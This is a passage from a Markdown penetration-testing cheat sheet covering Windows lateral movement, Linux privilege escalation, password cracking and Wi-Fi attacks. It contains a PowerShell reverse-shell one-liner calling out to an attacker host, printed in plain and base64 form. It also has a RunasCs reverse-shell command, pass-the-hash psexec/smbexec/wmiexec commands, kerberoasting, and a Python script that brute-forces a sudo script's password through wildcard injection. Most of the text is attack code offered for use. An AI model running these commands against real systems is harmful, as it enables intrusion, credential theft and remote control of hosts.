QB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA==' -silentcommand

Impacket v0.11.0 - Copyright 2023 Fortra
```

---

#### Decode Password

**[`^        back to top        ^`](#overview)**

```pwsh
PS C:\Users> echo 01000000d08c9ddf0115d1118c7a00c04fc297eb01000000cdfb54340c2929419cc739fe1a35bc88000000000200000000001066000000010000200000003b44db1dda743e1442e77627255768e65ae76e179107379a964fa8ff156cee21000000000e8000000002000020000000c0bd8a88cfd817ef9b7382f050190dae03b7c81add6b398b2d32fa5e5ade3eaa30000000a3d1e27f0b3c29dae1348e8adf92cb104ed1d95e39600486af909cf55e2ac0c239d4f671f79d80e425122845d4ae33b240000000b15cd305782edae7a3a75c7e8e3c7d43bc23eaae88fde733a28e1b9437d3766af01fdf6f2cf99d2a23e389326c786317447330113c5cfa25bc86fb0c6e1edda6 > test.txt
PS C:\Users> $EncryptedString = Get-Content .\test.txt
PS C:\Users> $SecureString = ConvertTo-SecureString $EncryptedString
PS C:\Users> $Credential = New-Object System.Management.Automation.PSCredential -ArgumentList "username",$SecureString
PS C:\Users> echo $Credential.GetNetworkCredential().password
f8gQ8fynP44ek1m3
```

---

#### Evil-WinRM

**[`^        back to top        ^`](#overview)**

Check users for accessebility to connect via winrm and connect to remote Windows machine via `winrm`:

```shell
poetry run crackmapexec winrm IP -u users.txt -p 'PASSWORD'

evil-winrm -i IP -u USERNAME -p 'PASSWORD'
```

Connect via `windrm` with hash:

```shell
evil-winrm -i IP -u 'USERNAME' -p 'HASH'
```

---

#### kerbrute

**[`^        back to top        ^`](#overview)**

Get valid users for domain:

```shell
cp /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt possible-usernames.txt
sed -i "s|$|@DOMAIN.COM|" possible-usernames.txt
git clone https://github.com/ropnop/kerbrute.git
cd kerbrute
go build
./kerbrute userenum -d DOMAIN.COM ../possible-usernames.txt --dc DOMAIN.COM
```

---

#### ntpdate

**[`^        back to top        ^`](#overview)**

Sync time with domain controller:

```shell
ntpdate -s dc01.<host>
```

---

#### powerview

**[`^        back to top        ^`](#overview)**

Manual enumeration with powerview can see the permissions:

```shell
faketime -f +7h impacket-getTGT <domain>/ldap_monitor:'PASSWORD'

export KRB5CCNAME=./ldap_monitor.ccache

faketime -f +7h python3 powerview.py <domain>/ldap_monitor@IP -k --no-pass --dc-ip IP --use-ldaps
[2024-02-07 21:49:23] LDAP Signing NOT Enforced!
(LDAPS)-[IP]-[rebound\ldap_monitor]
PV > Get-ObjectAcl -Identity SERVICEMGMT
```

---

#### psexec

**[`^        back to top        ^`](#overview)**

**Connection principle**: It is to upload a binary file to the target machine `C:\Windows` directory through the pipeline and create a service on the remote target machine. Then run the binary file through the service, and delete the service and the binary file after running. As it will backtrack the attack process through logs when the attack is traced. The script will be checked by antivirus software when executing the uploaded binary file. (For example, the following example uploaded lfLHJWHE.exe with the service name Zeno, all randomly generated.)

Connection conditions: open port `445`, any writable share for `IPC$` and `non-IPC$`. Because psexec has to write binary files to the target host. By default `C$` and admin$ are on.

```shell
psexec.py DOMAIN/administrator@dc01.<host> -hashes HASH
```

---

#### Rubeus

**[`^        back to top        ^`](#overview)**

Rubeus has a nopreauth parameter that can use the known username to perform Kerberoasting.

```shell
..\Rubeus-master\Rubeus\bin\Debug> .\Rubeus.exe kerberoast /nopreauth:username /domain:DOMAIN.COM /dc:dc01.DOMAIN.COM /ldaps /spns:users.txt /nowrap
```

---

#### RunasCs

**[`^        back to top        ^`](#overview)**

Getting reverse shell via `RunasCs`:

```shell
.\RunasCs.exe USERNAME PASSWORD cmd.exe -r REMOTE_IP:4444
```

> [!NOTE]
> [RunasCs](https://github.com/kraloveckey/ghostpack-binaries/tree/main/RunasCs) - Csharp and open version of windows builtin `runas.exe`.

---

#### smbexec

**[`^        back to top        ^`](#overview)**

**Connection Principle**: Similar to [psexec](#psexec), it creates a service on the remote system through file sharing, writes the command to be run through the service in a bat file to execute it, then writes the execution result in a file to get the output of the executed command, and finally deletes the bat file, the output file and the service. While this technique may help to evade AV, the creation or deletion of services generates a lot of logs, so it is easy to trace back.

By default the script uses UTF-8 encoding, while most domestic machines use the default GBK encoding, which will result in a messy display back, you can use the -codec parameter to specify the GBK encoding. eg: `python3 smbexec.py administrator:root@<host> -codec gbk (demo) plaintext password, same for hash`)

Sometimes you need to specify another share to connect to if the default C$ share is not enabled. The command to connect to the admin$ share is as follows: `python3 smbexec.py administrator:root@<host> -codec gbk -share admin$`.

```shell
smbexec.py DOMAIN/administrator@dc01.<host> -hashes HASH
```

---

#### wmiexec.py

**[`^        back to top        ^`](#overview)**

The script mainly uses WMI for command execution and does the best job of evading AV checks.

```shell
wmiexec.py DOMAIN/administrator@dc01.<host> -hashes HASH
```

---

### Linux Lateral Movement

**[`^        back to top        ^`](#overview)**

Several tools can help you save time during the enumeration process. These tools should only be used to save time knowing they may miss some privilege escalation vectors. Below is a list of popular Linux enumeration tools with links to their respective Github repositories.

> [!TIP]
> 1. [gtfobins](https://gtfobins.org) – Linux privilege escalation vectors.
>
> 2. [LinPeas](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS) is a script that search for possible paths to escalate privileges on Linux/Unix*/MacOS hosts. The checks are explained on [book.hacktricks.wiki](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html).
> 
> 3. Check the Local Linux Privilege Escalation checklist from [book.hacktricks.wiki](https://book.hacktricks.wiki/en/linux-hardening/linux-privilege-escalation-checklist.html).
> 
> 4. [LinEnum](https://github.com/rebootuser/LinEnum) – Scripted Local Linux Enumeration & Privilege Escalation Checks.
> 
> 5. [LES (Linux Exploit Suggester)](https://github.com/mzet-/linux-exploit-suggester) – Linux privilege escalation auditing tool.
> 
> 6. [Linux Smart Enumeration](https://github.com/diego-treitos/linux-smart-enumeration) – Linux enumeration tool for pentesting and CTFs with verbosity levels.
> 
> 7. [Linux Priv Checker](https://github.com/linted/linuxprivchecker) – a Linux Privilege Escalation Check Script.


Check `sudo` privileges:

```shell
sudo -l
```

---

#### Linux Search Non-Secure Files

**[`^        back to top        ^`](#overview)**

Finding common users:

```shell
awk -F: '{ if($3 >= 1000) print $1}' passwd >> users
```

Finding SUID executables (dind files with permission to execute files they normally would not be allowed to):

```shell
find / -perm -4000 2>/dev/null

find / -user root -perm -4000 -print 2>/dev/null

find / -perm -u=s -type f 2>/dev/null

find / -user root -perm -4000 -exec ls -ldb {} \;
```

Reading `bash_history` files:

```shell
for user in $(cat home_users); do echo $user; cat /home/$user/.bash_history ; echo -e "=====\n" ;done
```


Search in the files of directory `/etc` the string `pass`:

```shell
grep -i -r "pass" ./etc/
grep -Frlw "pass" ./etc/
```

---

#### Unsafe Bash

If we found something unsafe in the MYSQL bash script, [the unquoted variable comparison](https://github.com/anordal/shellharden/blob/master/how_to_do_things_safely_in_bash.md?source=post_page-----933488bfbfff--------------------------------).

```bash
Variable expansion:

    Good: "$my_var"
    Bad: $my_var

Command substitution:

    Good: "$(cmd)"
    Bad: $(cmd)
```

It seems he can sudo run a backup script located at `/opt/scripts/mysql-backup.sh`. Inspect the code of the script which reveals to be vulnerable to wildcard injection.

```bash
...
if [[ $DB_PASS == $USER_PASS ]]; then
...
```

Okay, but how to exploit it, after searching online I have [found out](https://mywiki.wooledge.org/BashPitfalls?source=post_page-----933488bfbfff--------------------------------) that if right side of `==` is not quoted then bash does pattern matching against it, instead of treating it as a string.

```bash
{valid_password_char}{*}
```

Using double brackets in the if comparison allows us to use wildcards to guess the password, using a process similar to blind sql injections. To find out more about the difference between single brackets and double brackets read this: https://www.baeldung.com/linux/bash-single-vs-double-brackets#4-pattern-matching. In summary, both conditions ```[[$DB_PASS == Password123!]] and [[$DB_PASS == P* ]]``` will be evaluated as true in the if statement. To brute force the password you can use 3 methods:

- **Manually**. Letter by letter, **not recommended**.
- **Semi-manually**. Create a file called letter containing all lower-case, upper-case and digits and bruteforce them using a loop. As soon as you find a new character, add it to the for loop (e.g. ...echo abcde*...) and repeat until no more letters are discovered. Add letters sequentially as you discover in each iteration. The first loop iteration would look like this:

    ```bash
    for i in $(cat letters);do echo a* | sudo /opt/scripts/mysql-backup.sh && echo "$i";done
    ```

- **Using a python script**. Elegant and fast. The machine also has perl installed. A proposed python script would be the following:

```python
import string
import os

chars = string.ascii_letters + string.digits
password=''
next=1

print("[+] Initializing bruteforce script...")
print("[+] Bruteforce in progress, please wait...")
while next==1:
        for i in chars:
                errorlevel=os.system("echo "+password+i+"* | sudo /opt/scripts/mysql-backup.sh >/dev/null 2>&1")
                if errorlevel==0:
                        password=password+i
                        print("[+] new character found: "+password)
                        next=1
                        break
                else: next=0
print("[+] Process terminated, root password is: "+password)
```

Or

We can guess or brute force the first password character followed by * to bypass the password prompt. And we can also brute force every character of the password till we found all characters of the password. Here is the python script, I used to brute force and extract the password.

```python
import string
import subprocess
all = list(string.ascii_letters + string.digits)
password = ""
found = False

while not found:
    for character in all:
        command = f"echo '{password}{character}*' | sudo /opt/scripts/mysql-backup.sh"
        output = subprocess.run(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True).stdout

        if "Password confirmed!" in output:
            password += character
            print(password)
            break
    else:
        found = True
```

Running it, the root mysql password is revealed in less than a minute, which turns out to be a reuse of the system's root password.

```shell
joshua@server:~$ nano 1.py
joshua@server:~$ python3 1.py
k
kl
klj
kljh
kljh1
kljh12
kljh12k
kljh12k3
kljh12k3j
kljh12k3jh
kljh12k3jha
kljh12k3jhas
kljh12k3jhask
kljh12k3jhaskj
kljh12k3jhaskjh
kljh12k3jhaskjh1
kljh12k3jhaskjh12
kljh12k3jhaskjh12k
kljh12k3jhaskjh12kj
kljh12k3jhaskjh12kjh
kljh12k3jhaskjh12kjh3
```

---

#### base64

**[`^        back to top        ^`](#overview)**

Base64 Encode/Decode:

```shell
echo "TEST" | base64
VEVTVAo=

echo "VEVTVAo=" | base64 --decode
TEST
```

##### Powershell ToBase64String and Linux Base64

```shell
echo -n '$client = New-Object System.Net.Sockets.TCPClient("<host>",4445);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()' | iconv -f UTF8 -t UTF16LE | base64

JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBO
AGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAPABoAG8AcwB0AD4A
IgAsADQANAA0ADUAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0
AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4A
LgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBl
AGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUA
bgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBP
AGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4A
QQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0
AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQA
ZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBu
AGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsA
IAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAg
AD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcA
ZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBX
AHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwA
ZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBl
AG4AdAAuAEMAbABvAHMAZQAoACkA
```

```shell
echo "JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAPABoAG8AcwB0AD4AIgAsADQANAA0ADUAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA" | base64 --decode

$client = New-Object System.Net.Sockets.TCPClient("<host>",4445);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

---

## 5. Password Cracking

**[`^        back to top        ^`](#overview)**

> [!TIP]
> 1. Google a hash or use [examples](https://hashcat.net/wiki/doku.php?id=example_hashes) before trying to crack it because you might save yourself a lot of time and trouble.
>
> 2. Use [Google Dorks](#google-dorks), [Chad](#chad), or [FOCA](#foca-fingerprinting-organizations-with-collected-archives) to find and download files, and within the files' metadata, domain usernames to brute force.
>
> 3. Keep in mind that you might lockout people's accounts.
>
> 4. Some web forms have CAPTCHA challenge and/or hidden submission token which may prevent you from brute forcing. If that is the case, try to submit a request without the CAPTCHA challenge response and submission token.
>
> 5. You can find a bunch of useful wordlists in [SecLists](#wordlists).


### 5.1 Useful Websites

**[`^        back to top        ^`](#overview)**

* [gchq.github.io/CyberChef](https://gchq.github.io/CyberChef) – the cyber Swiss army knife.
* [crackstation.net](https://crackstation.net) – massive password hash cracker.
* [onlinehashcrack.com](https://www.onlinehashcrack.com) – online hash cracking service.
* [hashkiller.io/listmanager](https://hashkiller.io/listmanager) – has many other tools.
* [hashes.com/en/decrypt/hash](https://hashes.com/en/decrypt/hash) – has many other tools.
* [weakpass.com/wordlist](https://weakpass.com/wordlist) – lots of password dumps.
* [packetstormsecurity.com/Crackers/wordlists](https://packetstormsecurity.com/Crackers/wordlists) – various wordlists and dictionaries.
* [hashcat](https://hashcat.net/wiki/doku.php?id=hashcat) – world's fastest password cracker.
* [hashcat example hashes](https://hashcat.net/wiki/doku.php?id=example_hashes) – identify hash types.
* [hivesystems.io/blog/are-your-passwords-in-the-green](https://www.hivesystems.io/blog/are-your-passwords-in-the-green) – password cracking time table.

---

### crunch

**[`^        back to top        ^`](#overview)**

Generate a lower-alpha-numeric wordlist:

```shell
crunch 4 6 -f /usr/share/crunch/charset.lst lalpha-numeric -o crunch_wordlist.txt
```

See the list of all available charsets or add your own in `charset.lst` located at `/usr/share/crunch/` directory.

Generate all the possible permutations from words:

```shell
crunch -o crunch_wordlist.txt -p admin 123 \!\"

crunch -o crunch_wordlist.txt -q words.txt
```

Generate all the possible combinations from a charset:

```shell
crunch 4 6 -o crunch_wordlist.txt -p admin123\!\"
```

| Option | Description |
| --- | --- |
| -d | Limits the number of consecutive characters |
| -f | Specifies a character set from a file |
| -i | Inverts the output |
| -l | When you use the -t option this option tells crunch which symbols should be treated as literals |
| -o | Specifies the file to write the output to |
| -p | Tells crunch to generate/permute words that don't have repeating characters |
| -q | Tells crunch to read a file and permute what is read |
| -r | Tells crunch to resume generate words from where it left off, -r only works if you use -o |
| -s | Specifies a starting string |
| -t | Specifies a pattern |

| Placeholder | Description |
| --- | --- |
| \@ | Lower case characters |
| \, | Upper case characters |
| \% | Numbers |
| \^ | Symbols |

**Unfortunately, there is no placeholder ranging from lowercase-alpha to symbols.**

Generate all the possible combinations from a placeholder:

```shell
crunch 10 10 -o crunch_wordlist.txt -t admin%%%^^

crunch 10 10 -o crunch_wordlist.txt -t admin%%%^^ -d 2% -d 1^

crunch 10 10 + + 123456 \!\" -o crunch_wordlist.txt -t admin@@%^^

crunch 10 10 -o crunch_wordlist.txt -t @dmin@@%^^ -l @aaaaaaaaa
```

---

### hash-identifier

**[`^        back to top        ^`](#overview)**

To identify a hash type, run the following tool:

```shell
hash-identifier
```

---

### Hashcat

**[`^        back to top        ^`](#overview)**

Hash identify:

```shell
hashcat --identify hash.txt
```

```shell
hashcat -m 1800 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
```

Example output:

```shell
$6$uWBSeTcoXXTBRkiL$S9ipksJfiZuO4bFI6I9w/iItu5.Ohoz3dABeF6QWumGBspUW378P1tlwak7NqzouoRTbrz6Ag0qcyGQxW192y/:qwe123!@#
```

Brute force MD5 hashes:

```shell
hashcat -m 0 -a 3 --session=cracking --force --status -O -o hashcat_results.txt hashes.txt
```

Brute force NetNTLMv1 hashes:

```shell
hashcat -m 5500 -a 3 --session=cracking --force --status -O -o hashcat_results.txt hashes.txt
```

Use `--session=<session_name>` to save, and continue your cracking progress later using `--restore`.

Continue cracking progress:

```shell
hashcat --session=cracking --restore
```

| Option | Description |
| --- | --- |
| -m | Hash-type, see references below |
| -a | Attack-mode, see references below |
| --force | Ignore warnings |
| --runtime | Abort session after X seconds of runtime |
| --status | Enable automatic update of the status screen |
| -o | Define outfile for recovered hash |
| --show | Show cracked passwords found in potfile |
| --session | Define specific session name |
| --restore | Restore session from --session |
| --restore-file-path | Specific path to restore file |
| -O | Enable optimized kernels (limits password length) |
| -1 | User-defined charset ?1 |
| -2 | User-defined charset ?2 |
| -3 | User-defined charset ?3 |
| -4 | User-defined charset ?4 |

**When specifying a user-defined charset, escape `?` with another `?` (i.e., use `??` instead of `\?`).**

| Hash Type | Description |
| --- | --- |
| 0 | MD5 |
| 100 | SHA1 |
| 1400 | SHA256 |
| 1700 | SHA512 |
| 200  | MySQL323 |
| 300  | MySQL4.1/MySQL5 |
| 1000 | NTLM |
| 5500 | NetNTLMv1-VANILLA / NetNTLMv1-ESS |
| 5600 | NetNTLMv2 |
| 2500 | WPA/WPA2 |
| 16800 | WPA-PMKID-PBKDF2 |
| 16500 | JWT (JSON Web Token) |

**For more hash types read the manual.**

| Attack Mode | Name |
| --- | --- |
| 0 | Straight |
| 1 | Combination |
| 3 | Brute Force |
| 6 | Hybrid Wordlist + Mask |
| 7 | Hybrid Mask + Wordlist |
| 9 | Association |

| Charset | Description |
| --- | --- |
| \?l | abcdefghijklmnopqrstuvwxyz |
| \?u | ABCDEFGHIJKLMNOPQRSTUVWXYZ |
| \?d | 0123456789 |
| \?s | \!\"\#\$\%\&\'\(\)\*\+\,\-\.\/\:\;\<\=\>\?\@\^\_\`\{\|\}\~ |
| \?a | \?l\?u\?d\?s |
| \?b | 0x00 - 0xff |

Dictionary attack:

```shell
hashcat -m 100 -a 0 --session=cracking --force --status -O B1B3773A05C0ED0176787A4F1574FF0075F7521E rockyou.txt

hashcat -m 5600 -a 0 --session=cracking --force --status -O -o hashcat_results.txt hashes.txt rockyou.txt
```

You can find `rockyou.txt` wordlist in [SecLists](#wordlists).

Brute force a hash using a placeholder:

```shell
hashcat -m 0 -a 3 --session=cracking --force --status -O cc158fa2f16206c8bd2c750002536211 -1 ?l?u -2 ?d?s ?1?l?l?l?l?l?2?2

hashcat -m 0 -a 3 --session=cracking --force --status -O 85fb9a30572c42b19f36d215722e1780 -1 \!\"\#\$\%\&\/\(\)\=??\* -2 ?d?1 ?u?l?l?l?l?2?2?2
```

hashcat in mask mode, e.x. password like this template - `{firstname}_{firstname backwards}_{randomly generated integer between 1 and 1,000,000,000}`:

```shell
nano hash.txt
abeb6f8eb5722b8ca3b45f6f72a0cf17c7028d62a15a30199347d9d74f39023f

hashcat -m 1400 hash.txt -a 3 susan_nasus_?d?d?d?d?d?d?d?d?d
```

hashcat with kerbrute:

```shell
./kerbrute userenum --dc <host> -d spookysec.local userlist.txt -t 100
GetNPUsers.py spookysec.local/svc-admin -request -no-pass -dc-ip <host>

hashcat --force -m 18200 -a 0 svc-admin.hash /usr/share/wordlists/rockyou.txt 
```

---

### Cracking the JWT

**[`^        back to top        ^`](#overview)**

Dictionary attack:

```shell
hashcat -m 16500 -a 3 --session=cracking --force --status -O eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJuYW1lIjoiSm9obiBEb2UifQ.xuEv8qrfXu424LZk8bVgr9MQJUIrp1rHcPyZw_KSsds
```

You can also check JWT cracking tool in project at [ivan-sincek/jwt-bf](https://github.com/ivan-sincek/jwt-bf).

---

### Hydra

**[`^        back to top        ^`](#overview)**

Dictionary attack on an HTTP POST login web form:

```shell
hydra -o hydra_results.txt -l admin -P rockyou.txt somesite.com http-post-form '/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed!'
```

When brute forcing a login web form, you must specify `Login=Login:<expected_message>` to distinguish between the successful and failed login attempts. Change the `username` and `password` request parameter names as necessary.

Dictionary attack on a Secure Shell (SSH) login:

```shell
hydra -o hydra_results.txt -L users.txt -P rockyou.txt 192.168.8.5 ssh
```

You can find a bunch of useful wordlists in [SecLists](#wordlists).

| Option | Description |
| --- | --- |
| -R | Restore a previous aborted/crashed session |
| -S | Perform an SSL connect |
| -O | Use old SSL v2 and v3 |
| -s | If the service is on a different default port, define it here |
| -l | Login with a login name |
| -L | Load several logins from a file |
| -p | Login with a password |
| -P | Load several passwords from a file |
| -x | Password brute force generation (MIN:MAX:CHARSET), type "-x -h" to get help |
| -y | Disable use of symbols in bruteforce |
| -e | Try "n" null password, "s" login as pass and/or "r" reversed login |
| -o | Write found login/password pairs to a file instead of stdout |
| -f/-F | Exit when a login/pass pair is found (-f per host, -F global) |
| -M | List of servers to attack, one entry per line, ':' to specify port |

| Supported Services |
| --- |
| ftps |
| https\-\{get\|post\}\-form |
| mysql |
| smb |
| smtps |
| snmp |
| ssh |
| telnets |
| vnc |

For more supported services read the manual.

| Brute Force Syntax | Description |
| --- | --- |
| MIN | Minimum number of characters in the password |
| MAX | Maximum number of characters in the password |
| CHARSET | Charset values are: "a" for lowercase letters, "A" for uppercase letters, "1" for numbers, and for all others, just add their real representation |

Brute force attack on FTP:

```shell
hydra -o hydra_results.txt -l admin -x 4:4:aA1\!\"\#\$\% 192.168.8.5 ftp
```

Some examples:

```shell
hydra -l <username> -P <password list> <host> http-post-form "/<login url>:username=^USER^&password=^PASS^:F=incorrect" -V -F -u

hydra -t 4 -l mike -P /usr/share/wordlists/rockyou.txt -vV <host> ftp
hydra -t 16 -l administrator -P /usr/share/wordlists/rockyou.txt -vV <host> ssh
hydra -l milesdyson -P /usr/share/wordlists/rockyou.txt -vV <host> smb
hydra -t 16 -L users.txt -p PASSWORD -vV <host> ssh
```

---

### John the Ripper

**[`^        back to top        ^`](#overview)**

Examples for crack:

```shell
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt

john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt --format=raw-sha256
```

---

### Password Spraying

**[`^        back to top        ^`](#overview)**

> [!TIP]
> 1. After you have collected enough usernames from the [reconnaissance phase](#1-reconnaissance), it is time to try and brute force some of them.
>
> 2. Find out how to generate a good password spraying wordlist in project at [ivan-sincek/wordlist-extender](https://github.com/ivan-sincek/wordlist-extender), but first you will need a few good keywords that describe your target.
>
> 3. Such keywords can include a company name, abbreviations, or words that describe the company's services, products, etc.
>
> 4. After you generated the wordlist, use it with tools such as [Hydra](#hydra), [Burp Suite Intruder](https://portswigger.net/burp/documentation/desktop/tools/intruder), etc., to brute force login web forms. Hydra can attack authentication mechanisms for all kinds of services and ports.
>
> 5. If strong password policy is enforced, lazy passwords usually start with one capitalized word followed by a few digits and one special character at the end (e.g., Password123!).
>
> 6. You can also use the generated wordlist with [hashcat](#hashcat), e.g., to crack NTLMv2 hashes that you have collected using LLMNR responder during a network penetration testing, etc.

---

## 6. Wi-Fi

**[`^        back to top        ^`](#overview)**

---

### Pixie Dust

**[`^        back to top        ^`](#overview)**

Scan avaliable an access point:

```shell
iwlist scanning
```

Pixie Dust attack on a specified BSSID with [oneshot](https://github.com/nikita-yfh/OneShot-C):

```shell
./oneshot -i wlan0 -K --bssid 02:00:00:00:01:00
```

Write `SSID` and `PSK` values to the `config` via `wpa_passphrase`:

```shell
wpa_passphrase ACCESS_POINT_SSID 'PASSWORD' > config
```

Connect to the Wi-Fi via `wpa_supplicant`:

```shell
wpa_supplicant -B -c config -i wlan0
```

Set the static IP to `wlan0` interface:

```shell
ifconfig wlan0 192.168.1.7 netmask 255.255.255.0

ifconfig
wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.1.7  netmask 255.255.255.0  broadcast 192.168.1.255
        inet6 fe80::ff:fe00:800  prefixlen 64  scopeid 0x20<link>
        ether 02:00:00:00:08:00  txqueuelen 1000  (Ethernet)
        RX packets 2  bytes 282 (282.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 10  bytes 1084 (1.0 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Or use another way for connecting to Wi-Fi. Configuration file `/etc/wpa_supplicant/wpa_supplicant-wlan0.conf`:

```shell
ctrl_interface=/var/run/wpa_supplicant
ctrl_interface_group=0
update_config=1

network={
  ssid="ACCESS_POINT_SSID"
  psk="PASSWORD"
  key_mgmt=WPA-PSK
  proto=WPA2
  pairwise=CCMP TKIP
  group=CCMP TKIP
  scan_ssid=1
}
```

Configuration file `/etc/systemd/network/25-wlan.network`:

```shell
[Match]
Name=wlan0

[Network]
DHCP=ipv4
```

Execute the command:

```shell
systemctl enable wpa_supplicant@wlan0.service
systemctl restart systemd-networkd.service
systemctl restart wpa_supplicant@wlan0.service
```

Find an active IP-addresses in the `wlan0` network:

```shell
for i in `seq 1 255`; do (ping -c 1 192.168.1.$i | grep "bytes from" &); done
```

---

### 7. One-Liners for Bug Bounty

**[`^        back to top        ^`](#overview)**

> A collection of one-liners and awesome for Bug Bounty Hunting.

**One line recon using pd tools:**

```shell
